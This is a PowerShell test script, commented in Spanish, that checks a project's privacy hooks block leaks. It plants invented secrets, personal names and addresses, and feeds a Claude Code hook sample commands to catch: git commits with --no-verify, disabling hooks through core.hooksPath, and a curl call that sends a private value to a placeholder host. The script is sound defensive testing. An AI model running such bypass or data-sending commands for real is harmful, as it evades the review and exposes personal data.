# Comprueba que la revisión de privacidad bloquea de verdad, con fugas inventadas en una copia temporal del proyecto.
# Sin -Parte lanza las partes a la vez: cada una usa su propia copia temporal.
param([ValidateSet('', 'Claves', 'Personales', 'Subidas', 'Paquetes', 'Claude')][string]$Parte = '')
$ErrorActionPreference = 'Stop'
[Console]::OutputEncoding = New-Object Text.UTF8Encoding($false)
if (!$Parte) {
    $partes = foreach ($n in 'Claves', 'Personales', 'Subidas', 'Paquetes', 'Claude') {
        $i = New-Object Diagnostics.ProcessStartInfo('powershell.exe', "-NoProfile -ExecutionPolicy Bypass -File `"$PSCommandPath`" -Parte $n")
        $i.UseShellExecute = $false; $i.RedirectStandardOutput = $true; $i.StandardOutputEncoding = New-Object Text.UTF8Encoding($false)
        $p = [Diagnostics.Process]::Start($i); , @($p, $p.StandardOutput.ReadToEndAsync())
    }
    $fallo = $false
    foreach ($p in $partes) { $p[0].WaitForExit(); Write-Output $p[1].Result.TrimEnd(); if ($p[0].ExitCode) { $fallo = $true } }
    if ($fallo) { Write-Output 'La revisión de privacidad NO está bien.'; exit 1 }
    Write-Output 'Todas las comprobaciones de privacidad pasan.'; exit 0
}

$raiz = Split-Path (Split-Path $PSScriptRoot)
$tmp = (New-Item -ItemType Directory (Join-Path ([IO.Path]::GetTempPath()) "pkdor-$([guid]::NewGuid())")).FullName
$pc = 'equipo' + 'secreto'; $nombre = 'Zutano ' + 'Pérez'
$env:GITHUB_ACTIONS = ''; $script:mal = 0
$u = New-Object Text.UTF8Encoding($false)
function Correr([string]$c) { $ErrorActionPreference = 'Continue'; $script:salida = (cmd /c "$c 2>&1" | Out-String); $LASTEXITCODE }
function Ver([string]$n, [bool]$ok) { if ($ok) { Write-Output "bien  $n" } else { $script:mal++; Write-Output "MAL   $n"; Write-Output $script:salida } }
function Limpiar { [void](Correr 'git reset -q --hard base'); [void](Correr 'git clean -fdq') }
function Bloquea([string]$n, [string]$archivo, $contenido) {
    [void](New-Item -ItemType Directory -Force (Split-Path "$tmp\c\$archivo"))
    if ($contenido -is [byte[]]) { [IO.File]::WriteAllBytes("$tmp\c\$archivo", $contenido) } else { [IO.File]::WriteAllText("$tmp\c\$archivo", $contenido, $u) }
    [void](Correr "git add -f -- `"$archivo`"")
    $r = Correr 'git commit -q -m prueba'
    Ver "bloquea: $n" ($r -ne 0 -and $script:salida -match 'BLOQUEADO: \d+ posible')
    Limpiar
}
try {
    # Copia de lo que hay ahora en la carpeta, con historia propia y un "GitHub" de mentira.
    [void](New-Item -ItemType Directory "$tmp\c")
    git init -q --bare "$tmp\remoto.git"; Set-Location "$tmp\c"; git init -q -b main .
    foreach ($f in (git -C $raiz -c core.quotepath=off ls-files -co --exclude-standard)) {
        if (!(Test-Path -LiteralPath "$raiz\$f")) { continue }
        [void](New-Item -ItemType Directory -Force (Split-Path "$tmp\c\$f")); Copy-Item -LiteralPath "$raiz\$f" "$tmp\c\$f"
    }
    git config user.name Prueba; git config user.email 'prueba@users.noreply.github.com'; git config core.autocrlf true; git config core.safecrlf false
    git remote add origin "$tmp\remoto.git"
    & "$tmp\c\codigo\seguridad\activar.ps1" | Out-Null
    [void](Correr 'git add -A')
    Ver 'bloquea: lista privada vacía' ((Correr 'git commit -q -m base') -ne 0)
    [IO.File]::WriteAllText("$tmp\c\datos\privado.txt", "$nombre`r`n$pc`r`n", $u)
    Ver 'deja pasar el proyecto limpio' ((Correr 'git commit -q -m base') -eq 0)
    git tag base
    if ($Parte -eq 'Paquetes') {
        $r = Start-Process cmd.exe -ArgumentList '/c chcp 65001>nul & powershell -NoProfile -ExecutionPolicy Bypass -File codigo\seguridad\revisar.ps1 -Modo Historial' -WorkingDirectory "$tmp\c" -WindowStyle Hidden -Wait -PassThru
        Ver 'funciona con la consola en UTF-8' ($r.ExitCode -eq 0)
    }

    if ($Parte -eq 'Claves') {
        $a = 'a1B2c3D4e5' * 5
        Bloquea 'clave de GitHub' 'codigo\x.cs' ('var t = "' + 'gh' + 'p_' + $a + '";')
        Bloquea 'clave privada' 'codigo\x.txt' ('-----BEGIN ' + 'RSA PRIVATE KEY-----')
        Bloquea 'contraseña escrita' 'codigo\x.cs' ('pass' + 'word = "Verano2026x"')
        Bloquea 'usuario y clave en una dirección' 'codigo\x.txt' ('https://ana:' + 'secreta1' + '@ejemplo.invalid/')
        Bloquea 'carpeta de Windows' 'codigo\x.cs' ('@"C:\Us' + 'ers\fulano\cosa"')
        Bloquea 'carpeta de Windows escapada' 'codigo\x.cs' ('"C:\\Us' + 'ers\\fulano\\cosa"')
        Bloquea 'correo' 'codigo\x.md' ('fulano' + '@' + 'ejemplo.com')
        Bloquea 'IP de la red' 'codigo\x.txt' ('10.20.' + '30.40')
        Bloquea 'IP pública' 'codigo\x.txt' ('81.42.' + '17.9')
        Bloquea 'dirección física' 'codigo\x.txt' ('a4:bb:6d:' + '12:34:56')
    }
    if ($Parte -eq 'Personales') {
        Bloquea 'nombre propio sin acentos y con puntos' 'codigo\x.txt' ('zutano' + '.perez')
        Bloquea 'nombre propio en mayúsculas' 'codigo\x.txt' $nombre.ToUpper()
        Bloquea 'nombre de otro PC en un texto UTF-16' 'codigo\x.txt' ([byte[]]((255, 254) + [Text.Encoding]::Unicode.GetBytes("es $($pc.ToUpper())")))
        Bloquea 'dato privado en el nombre del archivo' "codigo\$pc.txt" 'nada'
        Bloquea 'imagen sin aprobar' 'codigo\logo\captura.png' ([byte[]](137, 80, 78, 71, 0, 1, 2, 3))
        Bloquea 'driver sin aprobar' 'driver\mando\otro.sys' ([byte[]](77, 90, 0, 1, 2, 3))
        Bloquea 'archivo de datos' 'datos\ajustes.txt' 'ancho=1'
        Bloquea 'conexión sin pasar por el control' 'codigo\base\x.cs' ('var w = new ' + 'WebClient();')
        Bloquea 'memoria privada' 'memoria\x.md' 'nada'
        Bloquea 'ajustes personales de Claude' '.claude\settings.local.json' '{}'
        Bloquea 'tipo de archivo no previsto' 'codigo\x.json' '{}'
        [IO.File]::WriteAllText("$tmp\c\codigo\x.txt", 'nada', $u); git add codigo/x.txt
        Ver 'bloquea: dato en el mensaje del commit' ((Correr "git commit -q -m arreglo-$pc") -ne 0)
        git config user.email ('fulano' + '@' + 'ejemplo.com')
        Ver 'bloquea: autor con correo real' ((Correr 'git commit -q -m x') -ne 0)
    }
    if ($Parte -eq 'Subidas') {
        Ver 'deja subir el proyecto limpio' ((Correr 'git push -q origin main') -eq 0)
        [IO.File]::WriteAllText("$tmp\c\codigo\x.txt", 'nada', $u); git add codigo/x.txt; git config user.email ('fulano' + '@' + 'ejemplo.com')
        # Alguien se salta el control del commit, y además borra después el dato: la subida lo encuentra en la historia.
        [void](Correr 'git commit -q --no-verify -m x'); git config user.email 'prueba@users.noreply.github.com'
        Ver 'bloquea la subida: autor con correo real' ((Correr 'git push -q origin main') -ne 0); Limpiar
        [IO.File]::WriteAllText("$tmp\c\codigo\x.txt", $pc, $u); git add codigo/x.txt; [void](Correr 'git commit -q --no-verify -m x')
        git rm -q codigo/x.txt; [void](Correr 'git commit -q --no-verify -m y')
        Ver 'bloquea la subida: dato borrado que sigue en la historia' ((Correr 'git push -q origin main') -ne 0)
        Ver 'bloquea la subida: lo mismo en otra rama' ((Correr 'git push -q origin main:otra') -ne 0); Limpiar
        [void](Correr "git tag -a v9 -m $pc")
        Ver 'bloquea la subida: dato en una etiqueta' ((Correr 'git push -q origin v9') -ne 0); [void](Correr 'git tag -d v9')
        [void](Correr "git branch $pc")
        Ver 'bloquea la subida: dato en el nombre de la rama' ((Correr "git push -q origin $pc") -ne 0)
        $subido = @(git -C "$tmp\remoto.git" for-each-ref --format='%(objectname)')
        Ver 'al destino solo ha llegado lo limpio' ($subido.Count -eq 1 -and $subido[0] -eq (git rev-parse base))
    }
    if ($Parte -eq 'Paquetes') {
        $p = "$tmp\p\Pkdor Streaming Menu"; [void](New-Item -ItemType Directory $p); Copy-Item driver $p -Recurse
        [IO.File]::WriteAllText("$p\LEEME.txt", 'nada', $u); 'Pkdor Streaming Menu.exe', 'Pkdor Lanzador.exe' | ForEach-Object { [IO.File]::WriteAllBytes("$p\$_", [byte[]](77, 90, 0, 0)) }
        $rev = 'powershell -NoProfile -ExecutionPolicy Bypass -File codigo\seguridad\revisar.ps1 -Modo Paquete -Ruta'
        Ver 'deja pasar un paquete limpio' ((Correr "$rev `"$tmp\p`"") -eq 0)
        Rename-Item "$p\driver\mando\ViGEmBus.cat" 'x.cat'
        Ver 'bloquea: falta un archivo del driver del mando' ((Correr "$rev `"$tmp\p`"") -ne 0)
        Rename-Item "$p\driver\mando\x.cat" 'ViGEmBus.cat'
        [IO.File]::WriteAllBytes("$p\Pkdor Lanzador.exe", [byte[]](77, 90, 0, 0) + [Text.Encoding]::Unicode.GetBytes($pc))
        Compress-Archive $p "$tmp\p.zip"
        Ver 'bloquea: dato dentro de un programa del zip' ((Correr "$rev `"$tmp\p.zip`"") -ne 0)
        [IO.File]::WriteAllBytes("$p\Pkdor Lanzador.exe", [byte[]](77, 90, 0, 0)); [IO.File]::WriteAllText("$p\notas.txt", 'nada', $u)
        Ver 'bloquea: archivo de más en el paquete' ((Correr "$rev `"$tmp\p`"") -ne 0)
    }
    if ($Parte -eq 'Claude') {
        # Lo mismo que hace Claude Code: le pasa al hook la orden en JSON y lee su decisión.
        $sh = [IO.Path]::GetFullPath("$(git --exec-path)\..\..\..\bin\sh.exe")
        function Hook([string]$modo, [string]$herramienta, $datos) {
            [IO.File]::WriteAllText("$tmp\e.json", (@{ tool_name = $herramienta; cwd = "$tmp\c"; tool_input = $datos } | ConvertTo-Json -Depth 5 -Compress), $u)
            $r = Correr "`"$sh`" codigo/seguridad/hook-claude.sh $modo < `"$tmp\e.json`""
            if ($r -eq 0 -and !$script:salida.Trim()) { 'pasa' } elseif ($script:salida -match '"permissionDecision":\s*"(\w+)"') { $Matches[1] } else { 'error' }
        }
        function Decide([string]$n, [string]$esperado, [string]$modo, [string]$herramienta, $datos) { $d = Hook $modo $herramienta $datos; if ($d -ne $esperado) { $script:salida = "$d`n$($script:salida)" }; Ver "claude, ${esperado}: $n" ($d -eq $esperado) }
        $arroba = '@'; $perfil = 'C:\Us' + 'ers\fulano\notas.txt'
        Decide 'escribir código normal' 'pasa' archivo Write @{ file_path = "$tmp\c\codigo\x.cs"; content = 'var a = 1;' }
        Decide 'nombre privado en un archivo publicado' 'deny' archivo Write @{ file_path = "$tmp\c\codigo\x.cs"; content = "// $pc" }
        Decide 'nombre privado al editar' 'deny' archivo Edit @{ file_path = "$tmp\c\README.md"; old_string = 'a'; new_string = $nombre }
        Decide 'dato privado en la memoria privada' 'pasa' archivo Write @{ file_path = "$tmp\c\memoria\x.md"; content = $pc }
        Decide 'archivo de fuera del proyecto' 'pasa' archivo Write @{ file_path = "$tmp\x.md"; content = $pc }
        Decide 'conexión sin control' 'deny' archivo Write @{ file_path = "$tmp\c\codigo\base\x.cs"; content = 'var w = new ' + 'WebClient();' }
        Decide 'orden que no envía nada' 'pasa' consola Bash @{ command = "ls $pc" }
        Decide 'commit normal' 'pasa' consola Bash @{ command = 'git commit -q -m "arreglo del sonido"' }
        Decide 'saltar la revisión' 'deny' consola Bash @{ command = 'git commit --no-verify -m x' }
        Decide 'saltar la revisión, abreviado' 'deny' consola Bash @{ command = 'git commit -nm x' }
        Decide 'desactivar los ganchos' 'deny' consola PowerShell @{ command = 'git config core.hooksPath otra' }
        Decide 'consultar los ganchos' 'pasa' consola Bash @{ command = 'git config core.hooksPath' }
        Decide 'publicar sin revisar' 'deny' consola Bash @{ command = 'gh release create v9 a.zip' }
        Decide 'dato privado en una incidencia' 'deny' consola Bash @{ command = "gh issue create --title x --body `"falla en $pc`"" }
        [IO.File]::WriteAllText("$tmp\c\nota.txt", $pc, $u)
        Decide 'dato privado en un archivo adjunto' 'deny' consola Bash @{ command = 'gh issue create --title x --body-file nota.txt' }
        Decide 'ruta de este PC como argumento' 'pasa' consola Bash @{ command = "gh run download 1 --dir `"$perfil`"" }
        Decide 'dato privado por curl' 'ask' consola Bash @{ command = "curl https://ejemplo.invalid/?q=$pc" }
        Decide 'búsqueda normal' 'pasa' servicio WebSearch @{ query = 'Sunshine Moonlight sonido' }
        Decide 'correo en una búsqueda' 'ask' servicio WebSearch @{ query = "fulano${arroba}ejemplo.com" }
        Remove-Item "$tmp\c\datos\privado.txt"
        Decide 'sin lista privada no se escribe' 'deny' archivo Write @{ file_path = "$tmp\c\codigo\x.cs"; content = 'var a = 1;' }
        [void](Correr "`"$sh`" codigo/seguridad/hook-claude.sh inicio"); Ver 'claude: avisa al empezar si falta la lista' ($script:salida -match 'AVISO')
    }
}
finally { Set-Location $raiz; Remove-Item -LiteralPath $tmp -Recurse -Force }
exit [int]($script:mal -gt 0)
